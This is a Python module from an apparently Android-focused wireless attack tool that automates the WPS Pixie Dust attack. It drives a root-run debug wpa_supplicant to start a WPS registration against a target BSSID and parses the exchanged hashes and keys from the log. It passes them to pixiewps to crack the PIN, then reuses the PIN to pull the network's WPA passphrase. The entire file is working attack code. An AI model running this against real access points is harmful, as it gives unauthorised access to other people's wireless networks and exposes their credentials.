"""Native Pixie Dust using wpa_supplicant debug output and pixiewps.

No monitor mode and no packet injection are required: wpa_supplicant performs
the WPS registration exchange, its debug log exposes the M1/M3 values, and
pixiewps derives the PIN offline. This is the replacement for reaver on
Android, where the internal Wi-Fi driver normally cannot enter monitor mode.
"""

import re
import time
from pathlib import Path

from . import config as cfgmod
from .system import run, run_root, which
from .wps import WpsResult

REQUIRED_FIELDS = (
    "Enrollee Nonce",
    "DH own Public Key",
    "DH peer Public Key",
    "AuthKey",
    "E-Hash1",
    "E-Hash2",
)

_HEXDUMP_RE = re.compile(
    r"(Enrollee Nonce|DH own Public Key|DH peer Public Key|AuthKey|E-Hash1|E-Hash2|Network Key)"
    r"\s*-\s*hexdump\(len=\d+\):\s*([0-9A-Fa-f ]+)"
)


def pixiewps_path():
    return which("pixiewps")


def pixie_state():
    return {
        "pixiewps": bool(pixiewps_path()),
        "wpa_supplicant": bool(which("wpa_supplicant")),
        "wpa_cli": bool(which("wpa_cli")),
    }


def parse_wps_debug(text):
    """Extract WPS M1/M3 hexdump values from wpa_supplicant debug output."""
    fields = {}
    for line in (text or "").splitlines():
        match = _HEXDUMP_RE.search(line)
        if match:
            fields[match.group(1)] = re.sub(r"\s+", "", match.group(2)).upper()
    return fields


def parse_pixiewps_pin(text):
    match = re.search(r"WPS pin:\s*'?([0-9]{8})'?", text or "", re.IGNORECASE)
    if match:
        return match.group(1)
    if re.search(r"WPS pin:\s*'?<empty>'?", text or "", re.IGNORECASE):
        return "''"
    return ""


def _decode_network_key(value):
    try:
        decoded = bytes.fromhex(value or "").decode("utf-8", errors="replace")
    except ValueError:
        return ""
    return decoded.replace("\x00", "").strip()


def _wpa_cli(iface, ctrl_dir, args, timeout=20):
    binary = which("wpa_cli")
    if not binary:
        return None
    return run_root([binary, "-p", ctrl_dir, "-i", iface] + list(args), timeout=timeout)


def _start_debug_supplicant(iface):
    cfgmod.ensure_dirs()
    binary = which("wpa_supplicant")
    if not binary:
        return {"ok": False, "error": "wpa_supplicant is not installed"}
    ctrl_dir = cfgmod.data_dir() / "pixie-wpa"
    ctrl_dir.mkdir(parents=True, exist_ok=True)
    try:
        ctrl_dir.chmod(0o700)
    except OSError:
        pass
    conf = ctrl_dir / "wpa_supplicant.conf"
    conf.write_text(
        "ctrl_interface=DIR={} GROUP=0\nupdate_config=0\nap_scan=1\n".format(ctrl_dir),
        encoding="utf-8",
    )
    log_path = cfgmod.log_dir() / "pixie-wpa.log"
    log_path.write_text("", encoding="utf-8")
    pid_path = ctrl_dir / "wpa_supplicant.pid"
    socket_path = ctrl_dir / iface
    try:
        socket_path.unlink()
    except OSError:
        pass

    errors = []
    drivers = ("nl80211,wext,hostapd,wired", "nl80211,wext", "nl80211", "wext", None)
    for driver in drivers:
        command = [
            binary,
            "-B",
            "-K",
            "-d",
            "-i",
            iface,
            "-c",
            str(conf),
            "-P",
            str(pid_path),
            "-f",
            str(log_path),
        ]
        if driver:
            command.extend(["-D", driver])
        result = run_root(command, timeout=25)
        if result.code == 0:
            break
        errors.append((result.stderr or result.stdout or result.error or "failed").strip())
    else:
        detail = errors[-1] if errors else "unknown"
        if "busy" in detail.lower() or "in use" in detail.lower():
            detail += " (turn Wi-Fi off in Android settings or stop the system wpa_supplicant, then retry)"
        return {"ok": False, "error": "could not start wpa_supplicant: " + detail}

    for _ in range(50):
        if socket_path.exists():
            return {
                "ok": True,
                "ctrl_dir": str(ctrl_dir),
                "log": log_path,
                "pid": pid_path,
                "error": "",
            }
        time.sleep(0.2)
    return {"ok": False, "error": "wpa_supplicant started but the control socket did not appear"}


def _stop_debug_supplicant(iface, started):
    if not started.get("ok"):
        return
    _wpa_cli(iface, started["ctrl_dir"], ["terminate"], timeout=5)
    pid_path = started.get("pid")
    if pid_path and Path(pid_path).exists():
        pid = Path(pid_path).read_text(encoding="utf-8").strip()
        if pid.isdigit():
            run_root(["kill", pid], timeout=5)


def _wait_for_fields(log_path, timeout, on_line=None, need_network=False):
    deadline = time.time() + max(1, timeout)
    offset = 0
    text = ""
    fields = {}
    while time.time() < deadline:
        try:
            content = Path(log_path).read_text(encoding="utf-8", errors="replace")
        except OSError:
            content = ""
        if len(content) > offset:
            chunk = content[offset:]
            offset = len(content)
            text += chunk
            for line in chunk.splitlines():
                if on_line and any(
                    marker in line
                    for marker in (
                        "WPS:",
                        "WPS-FAIL",
                        "WSC_NACK",
                        "Network Key",
                        "Trying to associate",
                        "Associated with",
                    )
                ):
                    on_line(line.strip())
            fields = parse_wps_debug(text)
            if need_network and fields.get("Network Key"):
                break
            if not need_network and all(name in fields for name in REQUIRED_FIELDS):
                break
        time.sleep(0.2)
    return fields, text


def _run_pixiewps(fields, force=False):
    binary = pixiewps_path()
    if not binary:
        return "", "pixiewps is not installed"
    command = [
        binary,
        "--pke",
        fields.get("DH peer Public Key", ""),
        "--pkr",
        fields.get("DH own Public Key", ""),
        "--e-hash1",
        fields.get("E-Hash1", ""),
        "--e-hash2",
        fields.get("E-Hash2", ""),
        "--authkey",
        fields.get("AuthKey", ""),
        "--e-nonce",
        fields.get("Enrollee Nonce", ""),
    ]
    if force:
        command.append("--force")
    result = run(command, timeout=180)
    output = ((result.stdout or "") + "\n" + (result.stderr or "")).strip()
    return parse_pixiewps_pin(output), output


def run_pixie(iface, network, options=None, on_line=None, demo=False):
    options = options or {}
    bssid = getattr(network, "bssid", "") or ""
    ssid = getattr(network, "ssid", "") or ""
    if demo:
        lines = [
            "[i] DEMO: wpa_supplicant + pixiewps (no monitor mode)",
            "[i] Target: {} ({})".format(ssid or "(hidden)", bssid),
            "[+] CRACKED: Pixie Dust (demo)",
            "[+] PSK: demo-passphrase",
        ]
        for line in lines:
            if on_line:
                on_line(line)
        return WpsResult(ok=True, pin="12345670", psk="demo-passphrase", ssid=ssid)
    if not bssid:
        return WpsResult(error="Pixie Dust needs a BSSID")
    if not pixiewps_path():
        return WpsResult(
            error="pixiewps is not installed. Install it with: pkg install root-repo && pkg update -y && pkg install -y pixiewps"
        )
    if not which("wpa_cli"):
        return WpsResult(error="wpa_cli is not installed")
    started = _start_debug_supplicant(iface)
    if not started.get("ok"):
        return WpsResult(error=started.get("error", "could not start wpa_supplicant"))
    try:
        pin = str(options.get("pin") or "12345670")
        if on_line:
            on_line("[i] WPS_REG {} {}".format(bssid, pin))
        reply = ""
        for command_name in ("wps_reg", "WPS_REG"):
            response = _wpa_cli(iface, started["ctrl_dir"], [command_name, bssid, pin], timeout=20)
            reply = "" if response is None else ((response.stdout or "") + "\n" + (response.stderr or ""))
            if "UNKNOWN COMMAND" not in reply.upper():
                break
        else:
            return WpsResult(error="wpa_supplicant was built without WPS support (CONFIG_WPS=y)")
        fields, log_text = _wait_for_fields(
            started["log"], float(options.get("timeout") or 45), on_line=on_line
        )
        missing = [name for name in REQUIRED_FIELDS if not fields.get(name)]
        if missing:
            detail = (log_text or reply or "no WPS debug output").strip().splitlines()
            return WpsResult(
                error="not enough WPS data: missing {}. {}".format(
                    ", ".join(missing), detail[-1] if detail else ""
                )
            )
        if on_line:
            on_line("[i] Running pixiewps")
        found_pin, pixie_log = _run_pixiewps(fields, force=bool(options.get("pixie_force")))
        if not found_pin:
            return WpsResult(error="pixiewps found no PIN; the AP may not be Pixie Dust vulnerable", log=pixie_log)
        if on_line:
            on_line("[+] pixiewps PIN: {}".format(found_pin))
        _wpa_cli(iface, started["ctrl_dir"], ["wps_reg", bssid, found_pin], timeout=20)
        final_fields, final_log = _wait_for_fields(
            started["log"], float(options.get("timeout") or 45), on_line=on_line, need_network=True
        )
        psk = _decode_network_key(final_fields.get("Network Key"))
        if psk:
            return WpsResult(
                ok=True,
                pin=found_pin,
                psk=psk,
                ssid=ssid,
                backend="wpa_supplicant+pixiewps",
                log=pixie_log,
            )
        return WpsResult(
            pin=found_pin,
            error="Pixie found the PIN but the PSK was not captured; try the PIN with the normal PIN mode",
            log=(pixie_log + "\n" + final_log)[-4000:],
        )
    finally:
        _stop_debug_supplicant(iface, started)
